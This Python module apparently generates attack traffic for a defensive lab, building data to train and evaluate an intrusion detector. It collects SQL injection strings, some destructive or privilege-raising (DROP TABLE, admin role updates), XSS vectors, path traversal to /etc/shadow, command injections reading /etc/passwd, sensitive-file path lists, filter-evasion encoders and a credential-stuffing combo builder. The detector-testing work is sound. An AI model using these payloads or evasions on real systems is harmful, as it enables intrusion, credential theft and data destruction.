"""Attack payloads: where the red team gets its ammunition.

Real attackers rarely type payloads by hand. They feed their tools curated
*wordlists* - collections of SQL injection strings, XSS vectors, common file
names, leaked passwords, ... - that have been built by the security community
(here: the SecLists project). This module turns those raw files into clean,
de-duplicated Python lists the simulators can draw from.

Three ideas are important for building an honest dataset:

* **Provenance / fallback.** When the SecLists files are present we load them
  (``data/public/seclists``); when they are not, a small built-in list keeps
  every attack working. The code therefore never depends on a download.

* **Sharding.** :func:`shard` deterministically splits a pool into ``n``
  disjoint pieces using a *stable* hash (not Python's randomised ``hash()``).
  Two campaigns that use different shards send *different* payloads, so the
  payloads seen while building the *training* set never appear in the *test*
  set. This avoids a subtle form of data leakage that would make the model
  look better than it really is.

* **Evasion transforms.** Attackers obfuscate payloads to slip past naive
  filters (``SeLeCt``, ``UNION/**/SELECT``, ``%2527`` double-encoding, ...).
  The transforms here reproduce those tricks so we can measure how robust the
  detector is against obfuscation (the "evasion" variant / test set).
"""
from __future__ import annotations

import hashlib
import random
import re
from functools import lru_cache
from pathlib import Path

from aegis.config import resolve_path

# ---------------------------------------------------------------------------
# Stable hashing + sharding
# ---------------------------------------------------------------------------
_PCT_RE = re.compile(r"%[0-9a-fA-F]{2}")


def stable_hash(text: str) -> int:
    """A process-independent hash of ``text`` (unlike the built-in ``hash``).

    Python salts ``hash()`` differently on every run (PYTHONHASHSEED), which
    would make sharding non-reproducible. BLAKE2b gives the same number on
    every machine and every run, so a given payload always lands in the same
    shard.
    """
    digest = hashlib.blake2b(text.encode("utf-8", "replace"), digest_size=8).digest()
    return int.from_bytes(digest, "big")


def shard(pool: list[str], i: int, n: int) -> list[str]:
    """Return shard ``i`` of ``n`` of ``pool`` (``0 <= i < n``).

    The shards are a *partition*: every element belongs to exactly one shard,
    so different shards never share a payload (disjoint) and their union is the
    whole pool. Order within a shard follows the original order. Deterministic.
    """
    if n <= 1:
        return list(pool)
    i %= n
    return [p for p in pool if stable_hash(p) % n == i]


def _looks_encoded(payload: str) -> bool:
    """True if the payload already contains percent-encoding (e.g. ``%27``).

    Such payloads must be sent *as-is* (``raw=True``); re-encoding them would
    turn ``%27`` into ``%2527`` and change their meaning.
    """
    return bool(_PCT_RE.search(payload))


# ---------------------------------------------------------------------------
# Wordlist loading (SecLists files + built-in fallbacks)
# ---------------------------------------------------------------------------
_SECLISTS_DIR = "data/public/seclists"


def _clean_lines(text: str) -> list[str]:
    """Strip, drop comments (``#``) and over-long lines (>400), de-duplicate.

    Some wordlists put an explanation after a tab (``payload<TAB>comment``);
    we keep only the payload (everything before the first tab).
    """
    out: list[str] = []
    seen: set[str] = set()
    for raw in text.splitlines():
        line = raw.split("\t", 1)[0].strip()
        if not line or line.startswith("#"):
            continue
        if len(line) > 400:
            continue
        if line in seen:
            continue
        seen.add(line)
        out.append(line)
    return out


def _auth_transform(lines: list[str]) -> list[str]:
    """Resolve the ``<username>`` placeholder of login-bypass wordlists.

    Lines that still contain template placeholders such as
    ``<user-fieldname>`` are dropped (they are not usable as-is).
    """
    out: list[str] = []
    for line in lines:
        resolved = line.replace("<username>", "admin")
        if "<" in resolved and ">" in resolved:
            continue
        out.append(resolved)
    return out


def _blind_transform(lines: list[str]) -> list[str]:
    """Replace the ``__TIME__`` placeholder of blind-SQLi wordlists by a value."""
    return [line.replace("__TIME__", "3") for line in lines]


# kind -> (list of SecLists file names, built-in fallback, optional transform)
_SOURCES: dict[str, tuple[list[str], list[str], object]] = {
    "sqli": (
        ["Generic-SQLi.txt", "quick-SQLi.txt", "SQLi-Polyglots.txt"],
        ["' OR 1=1-- ", "1' OR '1'='1", "' OR 'a'='a", "1 OR 1=1", "') OR ('1'='1",
         "' AND 1=1-- ", "' AND 1=2-- ", "'; WAITFOR DELAY '0:0:3'-- "],
        None,
    ),
    "sqli_auth": (
        ["sqli.auth.bypass.txt", "MySQL-SQLi-Login-Bypass.fuzzdb.txt"],
        ["' OR 1=1-- ", "' OR '1'='1", "admin'-- ", "admin'#", "') OR ('1'='1'-- ",
         "' OR 1=1#", "\" OR \"\"=\"", "' OR 1=1 LIMIT 1-- "],
        _auth_transform,
    ),
    "sqli_blind": (
        ["Generic-BlindSQLi.fuzzdb.txt"],
        ["1 AND sleep(3)", "' AND sleep(3)-- ", "1) AND sleep(3)-- ",
         "' AND 1=1-- ", "' AND 1=2-- "],
        _blind_transform,
    ),
    "xss": (
        ["XSS-RSNAKE.txt", "XSS-BruteLogic.txt", "XSS-Jhaddix.txt", "XSS-payloadbox.txt",
         "XSS-Cheat-Sheet-PortSwigger.txt", "XSS-EnDe-evation.txt"],
        ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
         "<svg onload=alert(1)>", "\"><script>alert(1)</script>",
         "<body onpageshow=alert(1)>", "<details open ontoggle=alert(1)>",
         "javascript:alert(1)", "<iframe src=javascript:alert(1)>"],
        None,
    ),
    "lfi": (
        ["LFI-Jhaddix.txt"],
        ["../../../../etc/passwd", "../../../../../../etc/passwd",
         "%2e%2e%2f%2e%2e%2fetc/passwd", "..%2f..%2f..%2fetc%2fpasswd",
         "/etc/passwd", "....//....//etc/passwd", "..\\..\\..\\windows\\win.ini"],
        None,
    ),
    "cmdi": (
        ["command-injection-commix.txt"],
        [";id", "| id", "&& cat /etc/passwd", "`id`", "$(whoami)", "%0aid",
         "127.0.0.1;id", "127.0.0.1 && whoami"],
        None,
    ),
    "paths": (
        ["common.txt"],
        ["admin", "login", "robots.txt", "config", "backup", "test", "api",
         "uploads", "images", "css", "js", "index.php", "wp-admin", "phpmyadmin"],
        None,
    ),
    "passwords": (
        ["10k-most-common.txt"],
        ["password", "123456", "12345678", "qwerty", "123456789", "letmein",
         "cowboy", "taylor", "killer", "dragon", "monkey", "admin", "welcome"],
        None,
    ),
    "usernames": (
        ["top-usernames-shortlist.txt"],
        ["root", "admin", "test", "guest", "info", "user", "administrator",
         "support", "alice", "bob"],
        None,
    ),
    "names": (
        ["names.txt"],
        ["alice", "bob", "charlie", "david", "emma", "frank", "grace", "henry",
         "john", "jane", "karim", "lina", "mohamed", "nour", "omar", "sara"],
        None,
    ),
}

POOL_KINDS = tuple(_SOURCES)

_CACHE: dict[str, list[str]] = {}


def _read_seclists_file(name: str) -> list[str]:
    path: Path = resolve_path(f"{_SECLISTS_DIR}/{name}")
    if not path.exists():
        return []
    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return []
    return _clean_lines(text)


def get_pool(kind: str) -> list[str]:
    """Return the (cached) payload pool for ``kind`` (see :data:`POOL_KINDS`).

    Loads every available SecLists file for that kind; if none are present (or
    all empty) it returns the small built-in fallback so the lab still works
    with no downloads at all.
    """
    if kind not in _SOURCES:
        raise KeyError(f"unknown payload kind {kind!r}; known: {', '.join(POOL_KINDS)}")
    cached = _CACHE.get(kind)
    if cached is not None:
        return list(cached)

    files, fallback, transform = _SOURCES[kind]
    merged: list[str] = []
    seen: set[str] = set()
    for fname in files:
        for line in _read_seclists_file(fname):
            if line not in seen:
                seen.add(line)
                merged.append(line)
    if transform is not None:
        merged = transform(merged)  # type: ignore[operator]
        # de-duplicate again (a transform may collapse lines)
        merged = list(dict.fromkeys(merged))
    if not merged:
        merged = list(fallback)
    _CACHE[kind] = merged
    return list(merged)


def clear_cache() -> None:
    """Forget cached pools (used by tests)."""
    _CACHE.clear()


# ---------------------------------------------------------------------------
# Evasion transforms - reproduce the obfuscations attackers use to dodge filters
# ---------------------------------------------------------------------------
def ev_random_case(s: str, rng: random.Random) -> str:
    """``SELECT`` -> ``SeLeCt``: SQL keywords are case-insensitive, so random
    casing defeats filters that match a fixed spelling."""
    return "".join(c.upper() if (c.isalpha() and rng.random() < 0.5) else c for c in s)


def ev_comment_spaces(s: str, rng: random.Random) -> str:
    """``UNION SELECT`` -> ``UNION/**/SELECT``: an inline comment acts as a
    space for the SQL parser but breaks a naive ``"union select"`` signature."""
    return s.replace(" ", "/**/")


def ev_mysql_exec_comment(s: str, rng: random.Random) -> str:
    """``/*!50000UNION*/``: MySQL *executes* the content of ``/*! ... */``
    comments, so the query still runs while WAF signatures miss the keyword."""
    return re.sub(
        r"(?i)\b(UNION|SELECT|FROM|WHERE|OR|AND|ORDER|GROUP)\b",
        lambda m: f"/*!50000{m.group(0)}*/",
        s,
    )


_WS_ALTS = ["%09", "%0a", "%0b", "%0c", "%0d"]  # tab / LF / VT / FF / CR, URL-encoded


def ev_whitespace_alt(s: str, rng: random.Random) -> str:
    """Replace spaces with other whitespace the server accepts (tab, newline...),
    sent URL-encoded (``%09``) so they survive on the wire."""
    return re.sub(r" ", lambda m: rng.choice(_WS_ALTS), s)


_DOUBLE_ENC_KEYS = "'\"<>()=; "


def ev_url_double_encode(s: str, rng: random.Random) -> str:
    """Double-encode key characters: ``'`` -> ``%2527``. A gateway that decodes
    once still sees ``%27`` (not a quote), the application decodes twice."""
    out = []
    for c in s:
        if c in _DOUBLE_ENC_KEYS:
            out.append("%25" + format(ord(c), "02x"))
        else:
            out.append(c)
    return "".join(out)


_HTML_ENTITIES = {"<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;", "&": "&amp;"}


def ev_html_entities(s: str, rng: random.Random) -> str:
    """HTML-entity encode angle brackets / quotes (``<`` -> ``&lt;``): bypasses
    filters that look for literal ``<script>`` while still rendering in HTML."""
    return "".join(_HTML_ENTITIES.get(c, c) for c in s)


def ev_nested_tags(s: str, rng: random.Random) -> str:
    """Nested tags ``<scr<script>ipt>``: a filter that strips one ``<script>``
    leaves a valid ``<script>`` behind."""
    if "script" in s.lower():
        return re.sub(r"(?i)script", "scr<script>ipt", s, count=1)
    return s.replace("<", "<x>", 1) if "<" in s else s


def ev_fromcharcode(s: str, rng: random.Random) -> str:
    """Hide the JavaScript behind ``String.fromCharCode(...)`` so no banned
    token (``alert``) appears literally in the request."""
    codes = ",".join(str(ord(c)) for c in "alert(1)")
    return f"<script>eval(String.fromCharCode({codes}))</script>"


_UNUSUAL_XSS = [
    "<svg onload=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<body onpageshow=alert(1)>",
    "<img src=x onerror=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<marquee onstart=alert(1)>",
]


def ev_unusual_tags(s: str, rng: random.Random) -> str:
    """Swap for a vector using an uncommon tag/handler (``svg onload``,
    ``details ontoggle``, ``body onpageshow`` ...) that blocklists often miss."""
    return rng.choice(_UNUSUAL_XSS)


SQLI_EVASIONS = (ev_random_case, ev_comment_spaces, ev_whitespace_alt,
                 ev_mysql_exec_comment, ev_url_double_encode)
XSS_EVASIONS = (ev_random_case, ev_nested_tags, ev_html_entities,
                ev_url_double_encode, ev_fromcharcode, ev_unusual_tags)


def evade_sqli(s: str, rng: random.Random) -> str:
    """Apply a random, documented combination of SQL evasion transforms.

    Guaranteed to return a string different from the input (so the "evasion"
    variant is really obfuscated).
    """
    funcs = [ev_random_case, rng.choice([ev_comment_spaces, ev_whitespace_alt]),
             ev_mysql_exec_comment, ev_url_double_encode]
    rng.shuffle(funcs)
    out = s
    for f in funcs[: rng.randint(1, len(funcs))]:
        out = f(out, rng)
    if out == s:
        out = ev_url_double_encode(s, rng)
    if out == s:
        out = s + "/**/"
    return out


def evade_xss(s: str, rng: random.Random) -> str:
    """Apply a random, documented combination of XSS evasion transforms."""
    roll = rng.random()
    if roll < 0.18:
        return ev_unusual_tags(s, rng)
    if roll < 0.32:
        return ev_fromcharcode(s, rng)
    funcs = [ev_random_case, ev_nested_tags, ev_html_entities, ev_url_double_encode]
    rng.shuffle(funcs)
    out = s
    for f in funcs[: rng.randint(1, len(funcs))]:
        out = f(out, rng)
    if out == s:
        out = ev_url_double_encode(s, rng)
    if out == s:
        out = "<svg onload=alert(1)>" + s
    return out


# ---------------------------------------------------------------------------
# Canonical, known-good payloads (guarantee the "working" examples exist even
# if the SecLists files are missing or a shard drops them)
# ---------------------------------------------------------------------------
CANON_AUTH = [
    "admin' --", "admin'--", "admin'#", "' OR '1'='1", "' OR '1'='1'-- ",
    "' OR 1=1-- ", "' OR 1=1-- -", "' OR 1=1#", "') OR ('1'='1", "admin') -- ",
    "' OR 'a'='a", '" OR ""="', "' OR 1=1 LIMIT 1-- ",
]
CANON_UNION = [
    "' UNION SELECT username, password, role FROM users-- ",
    "' UNION SELECT username, password, role FROM users-- -",
    "x' UNION SELECT username,password,role FROM users-- ",
    "' UNION SELECT 1,2,3-- ",
    "-1 UNION SELECT username,password,role FROM users-- ",
    "' UNION SELECT name, sql, 3 FROM sqlite_master-- ",
]
CANON_BOOLEAN = [
    ("' AND 1=1-- ", "' AND 1=2-- "),
    ("1 AND 1=1", "1 AND 1=2"),
    ("' OR '1'='1", "' OR '1'='2"),
]
CANON_ERROR = [
    "'", '"', "')", "';", "'))", "' AND 1=CAST('x' AS int)-- ",
    "' AND extractvalue(1,concat(0x7e,version()))-- ",
]
# SQLite has no SLEEP(); randomblob(N) allocates N bytes and takes measurable
# time for a "time-based" test. N is kept moderate so it never hogs the CPU.
_BLOB = 30_000_000
CANON_TIME = [
    f"1 AND 1=(SELECT 1 FROM (SELECT randomblob({_BLOB}))x)",
    f"' AND 1=(SELECT randomblob({_BLOB}) IS NOT NULL)-- ",
    f"1; SELECT randomblob({_BLOB})-- ",
]
CANON_STACKED = [
    "1; SELECT 1-- ",
    "'; UPDATE users SET role='admin' WHERE username='admin'-- ",
    "1); DROP TABLE comments-- ",
    "'; INSERT INTO users(username,password,role) VALUES('x','x','admin')-- ",
]


def build_sqli_items(variant: str, shard_i: int, n_shards: int, seed: int) -> list[tuple[str, str, bool]]:
    """Build ``(category, payload, raw)`` tuples for an SQLi campaign.

    ``category`` tells the simulator which endpoint fits best (auth bypass ->
    ``/login``, the rest -> ``/search`` or ``/product``). ``raw`` is True when
    the payload is already percent-encoded and must be sent verbatim.
    """
    items: list[tuple[str, str, bool]] = []
    # Canonical, known-good payloads first (one of each family) so even a short
    # run exercises every SQLi technique...
    for p in CANON_AUTH:
        items.append(("auth", p, False))
    for p in CANON_UNION:
        items.append(("union", p, False))
    for p in CANON_ERROR:
        items.append(("error", p, False))
    for p in CANON_TIME:
        items.append(("time", p, False))
    for p in CANON_STACKED:
        items.append(("stacked", p, False))
    for a, b in CANON_BOOLEAN:
        items.append(("boolean", a, False))
        items.append(("boolean", b, False))
    # ...then the large SecLists pools for breadth in longer runs.
    for p in get_pool("sqli_auth"):
        items.append(("auth", p, _looks_encoded(p)))
    for p in get_pool("sqli"):
        items.append(("generic", p, _looks_encoded(p)))
    for p in get_pool("sqli_blind"):
        items.append(("generic", p, _looks_encoded(p)))

    # de-duplicate on the payload text, keep first category
    uniq: list[tuple[str, str, bool]] = []
    seen: set[str] = set()
    for cat, p, raw in items:
        if p in seen:
            continue
        seen.add(p)
        uniq.append((cat, p, raw))

    sharded = [it for it in uniq if n_shards <= 1 or stable_hash(it[1]) % n_shards == shard_i % n_shards]
    if not sharded:
        sharded = uniq

    if variant == "evasion":
        rng = random.Random(seed ^ 0x5017)
        sharded = [(cat, evade_sqli(p, rng), True) for cat, p, _ in sharded]
    return sharded


def build_xss_payloads(variant: str, shard_i: int, n_shards: int, seed: int) -> list[tuple[str, bool]]:
    """Build ``(payload, raw)`` tuples for an XSS campaign."""
    pool = list(dict.fromkeys(get_pool("xss")))
    sharded = shard(pool, shard_i, n_shards) if n_shards > 1 else pool
    if not sharded:
        sharded = pool
    if variant == "evasion":
        rng = random.Random(seed ^ 0x5355)
        return [(evade_xss(p, rng), True) for p in sharded]
    return [(p, _looks_encoded(p)) for p in sharded]


JUICY_PATHS = [
    "/.env", "/.env.bak", "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql", "/admin", "/admin/",
    "/administrator", "/phpmyadmin/", "/wp-login.php", "/wp-admin/", "/server-status",
    "/config.php.bak", "/config.php~", "/.htaccess", "/.htpasswd", "/.aws/credentials",
    "/.ssh/id_rsa", "/web.config", "/.DS_Store", "/composer.json", "/package.json",
    "/actuator/health", "/debug", "/phpinfo.php", "/info.php", "/test.php", "/.well-known/",
]


def build_recon_paths(shard_i: int, n_shards: int, seed: int, shuffle: bool = False) -> list[str]:
    """Build the list of URL paths a content-discovery scan will request."""
    base = ["/" + p.lstrip("/") for p in get_pool("paths")]
    paths = list(dict.fromkeys(base + JUICY_PATHS))
    sharded = shard(paths, shard_i, n_shards) if n_shards > 1 else paths
    if not sharded:
        sharded = paths
    sharded = list(sharded)
    if shuffle:
        random.Random(seed ^ 0x5EC0).shuffle(sharded)
    return sharded


_TRAVERSAL_TARGETS = [
    "etc/passwd", "etc/hosts", "etc/shadow", "srv/shop/config.py",
    "windows/win.ini", "windows/system32/drivers/etc/hosts", "proc/self/environ",
]


def build_traversal_payloads(shard_i: int, n_shards: int, seed: int) -> list[tuple[str, bool]]:
    """Build ``(payload, raw)`` tuples for a path-traversal campaign.

    Mixes hand-written depth/encoding variants with the SecLists LFI list.
    """
    items: list[tuple[str, bool]] = []
    for tgt in _TRAVERSAL_TARGETS:
        for depth in range(1, 9):               # ../ repeated 1..8 times
            items.append(("../" * depth + tgt, False))
        items.append(("/" + tgt, False))                             # absolute path
        items.append(("....//" * 4 + tgt, False))                    # ....// filter bypass
        items.append(("..\\" * 4 + tgt.replace("/", "\\"), False))   # windows backslash
        items.append(("..%2f" * 4 + tgt, True))                      # URL-encoded slash
        items.append(("%2e%2e%2f" * 4 + tgt, True))                  # URL-encoded dots+slash
        items.append(("%252e%252e%252f" * 4 + tgt, True))            # double-encoded
        items.append(("../" * 4 + tgt + "%00", True))                # null-byte truncation
    for p in get_pool("lfi"):
        items.append((p, _looks_encoded(p)))

    uniq = list(dict.fromkeys(items))
    payloads_only = [p for p, _ in uniq]
    keep = set(shard(payloads_only, shard_i, n_shards)) if n_shards > 1 else None
    sharded = [it for it in uniq if keep is None or it[0] in keep]
    return sharded or uniq


CMDI_BASICS = [
    "127.0.0.1;id", "127.0.0.1 | whoami", "127.0.0.1 && cat /etc/passwd",
    "127.0.0.1 `id`", "127.0.0.1 $(whoami)", "127.0.0.1%0aid", "127.0.0.1|id",
    "127.0.0.1; cat /etc/passwd", "127.0.0.1; uname -a", "127.0.0.1 && ls -la",
    "; ping -c1 127.0.0.1", "| id", "$(cat /etc/passwd)", "`whoami`", "& whoami",
]


def build_cmdi_payloads(shard_i: int, n_shards: int, seed: int) -> list[tuple[str, bool]]:
    """Build ``(payload, raw)`` tuples for a command-injection campaign."""
    items: list[tuple[str, bool]] = [(p, _looks_encoded(p)) for p in CMDI_BASICS]
    for p in get_pool("cmdi"):
        if len(p) <= 200:
            items.append((p, _looks_encoded(p)))
    uniq = list(dict.fromkeys(items))
    payloads_only = [p for p, _ in uniq]
    keep = set(shard(payloads_only, shard_i, n_shards)) if n_shards > 1 else None
    sharded = [it for it in uniq if keep is None or it[0] in keep]
    return sharded or uniq


_EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "hotmail.com", "outlook.com",
                  "proton.me", "aegis-shop.lab"]


@lru_cache(maxsize=1)
def _valid_pairs() -> tuple[tuple[str, str], ...]:
    # Imported lazily to avoid a hard import cycle at module load.
    from aegis.lab.accounts import LAB_USERS
    return tuple((u.username, u.password) for u in LAB_USERS)


def build_combo_list(n: int, seed: int, shard_i: int = 0, n_shards: int = 1,
                     valid_ratio: float = 0.03) -> list[tuple[str, str]]:
    """Build a synthetic "leaked combo list" of ``(identity, password)`` pairs.

    Credential stuffing replays pairs leaked from *other* sites. About
    ``valid_ratio`` (3%) of the pairs are real lab accounts (so a few logins
    succeed when the IPS is off); the rest are random noise (a name or an email
    plus a common password).
    """
    rng = random.Random((seed & 0xFFFFFFFF) ^ 0xC0FFEE)
    names = get_pool("names")
    passwords = get_pool("passwords")
    valid = list(_valid_pairs())

    combos: list[tuple[str, str]] = []
    for _ in range(max(0, n)):
        if valid and rng.random() < valid_ratio:
            combos.append(rng.choice(valid))         # real account (username + its password)
        else:
            name = rng.choice(names)
            identity = name if rng.random() < 0.5 else f"{name}@{rng.choice(_EMAIL_DOMAINS)}"
            combos.append((identity, rng.choice(passwords)))

    uniq = list(dict.fromkeys(combos))
    if n_shards > 1:
        uniq = [c for c in uniq if stable_hash(f"{c[0]}:{c[1]}") % n_shards == shard_i % n_shards]
    return uniq
